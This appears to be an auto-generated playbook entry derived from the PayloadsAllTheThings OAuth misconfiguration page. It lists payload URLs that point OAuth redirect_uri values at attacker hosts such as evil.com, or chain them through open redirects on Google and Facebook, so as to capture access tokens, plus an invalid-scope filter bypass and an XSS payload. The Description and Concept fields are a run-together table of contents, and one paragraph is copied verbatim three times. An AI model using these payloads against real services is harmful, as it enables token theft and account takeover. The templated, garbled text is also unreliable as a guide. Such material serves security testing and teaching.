# OAuth Misconfiguration

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-5236ED4BD4435120`
> Repository: swisskyrepo/PayloadsAllTheThings
> Original path: OAuth Misconfiguration/README.md
> Source: https://github.com/swisskyrepo/PayloadsAllTheThings/blob/08ea40e77db3f42ef8f20c65196f3936a19b6c86/OAuth%20Misconfiguration/README.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

Stealing OAuth Token via referer Grabbing OAuth Token via redirect_uri Executing XSS via redirect_uri OAuth Private Key Disclosure Authorization Code Rule Violation Cross-Site Request Forgery Labs References

## Concept

Stealing OAuth Token via referer Grabbing OAuth Token via redirect_uri Executing XSS via redirect_uri OAuth Private Key Disclosure Authorization Code Rule Violation Cross-Site Request Forgery Labs References

## Objective

Reproduce the documented solution for OAuth Misconfiguration and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Grabbing OAuth Token via redirect_uri
- Grabbing OAuth Token via redirect_uri (command 2)
- Grabbing OAuth Token via redirect_uri (command 3)
- Executing XSS via redirect_uri

## Phases

### analysis: Grabbing OAuth Token via redirect_uri

Redirect to a controlled domain to get the access token Redirect to an accepted Open URL in to get the access token OAuth implementations should never whitelist entire domains, only a few URLs so that “redirect_uri” can’t be pointed to an Open Redirect. Sometimes you need to change the scope to an invalid one to bypass a filter on redirect_uri:

```bash
https://www.example.com/signin/authorize?[...]&redirect_uri=https://demo.example.com/loginsuccessful
https://www.example.com/signin/authorize?[...]&redirect_uri=https://localhost.evil.com
```

### analysis: Grabbing OAuth Token via redirect_uri (command 2)

Redirect to a controlled domain to get the access token Redirect to an accepted Open URL in to get the access token OAuth implementations should never whitelist entire domains, only a few URLs so that “redirect_uri” can’t be pointed to an Open Redirect. Sometimes you need to change the scope to an invalid one to bypass a filter on redirect_uri:

```bash
https://www.example.com/oauth20_authorize.srf?[...]&redirect_uri=https://accounts.google.com/BackToAuthSubTarget?next=https://evil.com
https://www.example.com/oauth2/authorize?[...]&redirect_uri=https%3A%2F%2Fapps.facebook.com%2Fattacker%2F
```

### analysis: Grabbing OAuth Token via redirect_uri (command 3)

Redirect to a controlled domain to get the access token Redirect to an accepted Open URL in to get the access token OAuth implementations should never whitelist entire domains, only a few URLs so that “redirect_uri” can’t be pointed to an Open Redirect. Sometimes you need to change the scope to an invalid one to bypass a filter on redirect_uri:

```bash
https://www.example.com/admin/oauth/authorize?[...]&scope=a&redirect_uri=https://evil.com
```

### analysis: Executing XSS via redirect_uri

Perform the documented Executing XSS via redirect_uri step.

```bash
https://example.com/oauth/v1/authorize?[...]&redirect_uri=data%3Atext%2Fhtml%2Ca&state=alert('XSS')
```

## Source

- Repository: `swisskyrepo/PayloadsAllTheThings`
- Path: `OAuth Misconfiguration/README.md`
- Commit: `08ea40e77db3f42ef8f20c65196f3936a19b6c86`
- URL: https://github.com/swisskyrepo/PayloadsAllTheThings/blob/08ea40e77db3f42ef8f20c65196f3936a19b6c86/OAuth%20Misconfiguration/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
